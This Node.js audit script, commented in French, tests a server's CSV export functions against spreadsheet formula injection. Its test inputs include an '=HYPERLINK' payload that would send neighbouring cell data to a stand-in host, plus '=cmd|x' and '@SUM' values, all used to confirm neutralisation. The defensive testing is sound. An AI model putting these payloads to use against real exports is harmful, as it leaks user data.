// ═══════════════════════════════════════════════════════════════════════════
// AUDIT : UNE CELLULE DE CSV DU SERVEUR N'EST JAMAIS UNE FORMULE (29 déc., revue api-sécurité n° 15)
//        node scripts/audit-csv-serveur-sans-formule.cjs [--mutation]
// ═══════════════════════════════════════════════════════════════════════════
// Le nom d'un créateur vient du formulaire PUBLIC « Devenir créateur VRM » ; il part tel quel dans le relevé du mois, le CSV
// des virements (montants, références, IBAN masqués), l'export d'un partenaire et son suivi. Une cellule « =HYPERLINK(…) »
// ouverte dans Excel enverrait les cellules voisines ailleurs.
//   S1 api/_lib/cellule-csv.js porte EXACTEMENT la règle de l'app (src/celluleCsv.js, corps de `sansFormule` identique).
//   S2 chaque fabricant de cellule de affiliation.js, partenaires-regle.js, partenaires-suivi.js, ebay-impayes-frais.js passe
//      par `champCsv` (aucune ligne ne double plus les guillemets à la main).
//   S3 EXÉCUTE csvReleve, csvVirements, csvPartenaire, csvSuivi, csvFrais avec un nom / une raison piégés : la cellule sort
//      précédée d'une apostrophe ; un montant négatif reste un nombre.
//   S4 EXÉCUTE candidaturePropre : un nom qui commence par = + - @ est refusé ; nomValide (partenaires.js) le refuse aussi.
// `--mutation` : la règle affaiblie (apostrophe retirée, un fabricant revenu à la main, le refus du nom retiré) ⇒ ROUGE.
'use strict';
const path = require('path'), fs = require('fs'), os = require('os');
const { pathToFileURL } = require('url');
const RACINE = path.join(__dirname, '..');
let ko = 0, ok = 0; const dit = (c, m, d) => { if (c) ok++; else ko++; console.log((c ? '  ✅ ' : '  ❌ ') + m + (d ? ' — ' + d : '')); };
const FABRICANTS = ['api/_lib/affiliation.js', 'api/_lib/partenaires-regle.js', 'api/_lib/partenaires-suivi.js', 'api/_lib/ebay-impayes-frais.js'];
const sansCommentaires = (t) => t.split('\n').map((l) => (/^\s*\/\//.test(l) ? '' : l.replace(/\s\/\/ .*$/, ''))).join('\n');
const corps = (t) => { const m = t.match(/const NOMBRE = [^\n]*\nexport const sansFormule = \(v\) => \{[\s\S]*?\n\};/); return m ? m[0].replace(/\s+\/\/[^\n]*/g, '') : null; };

async function tourner(mutation) {
  ko = 0; ok = 0;
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'csv-serveur-'));
  fs.cpSync(path.join(RACINE, 'api', '_lib'), path.join(base, 'api', '_lib'), { recursive: true });
  fs.writeFileSync(path.join(base, 'package.json'), '{"type":"module"}');
  const ecr = (f, a, b) => { const p = path.join(base, f); const s = fs.readFileSync(p, 'utf8'); if (!s.includes(a)) throw new Error('ancre introuvable : ' + f + ' ' + a.slice(0, 50)); fs.writeFileSync(p, s.replace(a, b)); };
  if (mutation === 'prefixe') ecr('api/_lib/cellule-csv.js', `? "'" + s : s`, '? s : s');
  if (mutation === 'fabricant') ecr('api/_lib/partenaires-regle.js', 'const champ = champCsv;', `const champ = (v) => { const t = String(v == null ? '' : v); return /[;"\\n\\r]/.test(t) ? '"' + t.replace(/"/g, '""') + '"' : t; };`);
  if (mutation === 'nom') ecr('api/_lib/affiliation.js', ' || commenceParFormule(nom)) return', ') return');
  try {
    // S1
    const app = corps(fs.readFileSync(path.join(RACINE, 'src', 'celluleCsv.js'), 'utf8'));
    const srv = corps(fs.readFileSync(path.join(base, 'api', '_lib', 'cellule-csv.js'), 'utf8'));
    dit(app && srv && app === srv, 'S1 api/_lib/cellule-csv.js : la même règle que src/celluleCsv.js (corps identique)');
    // S2
    for (const f of FABRICANTS) {
      const t = sansCommentaires(fs.readFileSync(path.join(base, f), 'utf8'));
      const main = t.split('\n').filter((l) => /replace\(\/"\/g, ?'""'\)/.test(l));
      dit(!main.length && /import \{[^}]*\bchampCsv\b[^}]*\} from '\.\/cellule-csv\.js'/.test(t), `S2 ${f} : ses cellules passent par \`champCsv\``, main.map((l) => l.trim().slice(0, 80)).join(' | '));
    }
    // S3
    const imp = (f) => import(pathToFileURL(path.join(base, f)).href + '?m=' + mutation);
    const A = await imp('api/_lib/affiliation.js'), R = await imp('api/_lib/partenaires-regle.js'), S = await imp('api/_lib/partenaires-suivi.js'), E = await imp('api/_lib/ebay-impayes-frais.js');
    const PIEGE = '=HYPERLINK("https://x.example/?d="&B2,"Voir")';
    const neutre = (csv) => typeof csv === 'string' && csv.includes(`"'=HYPERLINK(""https://x.example/?d=""&B2,""Voir"")"`) && !/(^|;)"?=HYPERLINK/m.test(csv);
    const rel = A.csvReleve({ mois: '2026-12', partenaires: [{ id: 'p1', nom: PIEGE, code: '@code' }], commissions: [], versements: [] });
    dit(neutre(rel) && rel.includes(";'@code;"), 'S3 csvReleve : le nom et le code piégés sortent neutralisés', (rel || '').split('\r\n')[1]);
    const vir = A.csvVirements({ aPayer: [{ nom: PIEGE, sorte: 'createur', code: 'C1', centimes: 1250, reference: '+ref', iban: { masque: '•••• 1234' } }] }, '2026-12');
    dit(neutre(vir) && vir.includes(";'+ref;"), 'S3 csvVirements : nom et référence piégés neutralisés', vir.split('\r\n')[1]);
    const par = R.csvPartenaire({ partenaire: { nom: PIEGE, code: 'C1' }, commissions: [{ filleul: 'f1', mois: '2026-12', paye_le: '2026-12-03', montant_centimes: 300, annulee_raison: '-cmd|x' }], versements: [] });
    dit(neutre(par) && par.includes(";'-cmd|x"), 'S3 csvPartenaire : nom et raison piégés neutralisés', par.split('\r\n')[1]);
    const sui = S.csvSuivi({ abonnes: [{ rang: 1, arrivee: '2026-12-01', plan: 'pro', intervalle: 'mois', etat: 'actif', moisPayes: 1, commissions: [{ payeLe: '2026-12-01', factureCentimes: 1999, rembourseCentimes: -150, taux: 20, montantCentimes: 400, dueLe: '', etat: 'due', verseLe: '', raison: PIEGE }] }] });
    dit(neutre(sui) && /;-1,50;/.test(sui), 'S3 csvSuivi : la raison piégée neutralisée, un montant négatif reste un nombre', sui.split('\r\n')[1]);
    const fr = E.csvFrais({ comptees: [], aPart: [{ date: null, orderId: '@SUM(A1:A9)', ecart: 'x' }], n: 0, sur: 1, totaux: {} }, { entetes: ['a'], sansTotal: true });
    dit(fr.includes("'@SUM(A1:A9)") && !/(^|;)@SUM/m.test(fr), 'S3 csvFrais (eBay) : la cellule piégée neutralisée', fr.split('\r\n')[1]);
    // S4
    const cand = (nom) => A.candidaturePropre({ nom, email: 'a@exemple.test', reseaux: 'insta @x', langue: 'fr', reglement: A.REGLEMENT_VERSION, ouvert_ms: 9000 });
    dit(['=cmd|x', '+33 x', '@SUM(A1)', '-x'].every((n) => cand(n).raison === 'nom') && cand('Marie Dupont').ok === true, 'S4 candidaturePropre : un nom-formule est refusé, un nom ordinaire passe');
    const p = sansCommentaires(fs.readFileSync(path.join(base, 'api', '_lib', 'partenaires.js'), 'utf8'));
    dit(/const nomValide = [^\n]*!commenceParFormule\(t\)/.test(p), 'S4 nomValide (partenaires.js) refuse un nom-formule');
  } catch (e) { dit(false, 'exécution', String(e && e.stack || e).split('\n').slice(0, 3).join(' ')); }
  finally { fs.rmSync(base, { recursive: true, force: true }); }
  return ko;
}
(async () => {
  if (process.argv.includes('--mutation')) {
    let tous = true;
    for (const m of ['prefixe', 'fabricant', 'nom']) { console.log(`── mutation ${m}`); const k = await tourner(m); console.log(k ? `  → rouge (${k}) : attendu` : '  → VERT : la mutation n’est pas vue'); if (!k) tous = false; }
    console.log(tous ? '\n✅ chaque mutation rend l’audit rouge' : '\n❌ une mutation passe'); process.exit(tous ? 0 : 1);
  }
  const k = await tourner(null);
  console.log(k ? `\n❌ ${k} échec(s) · ${ok} ✅` : `\n✅ tout est vert · ${ok} ✅`);
  process.exit(k ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
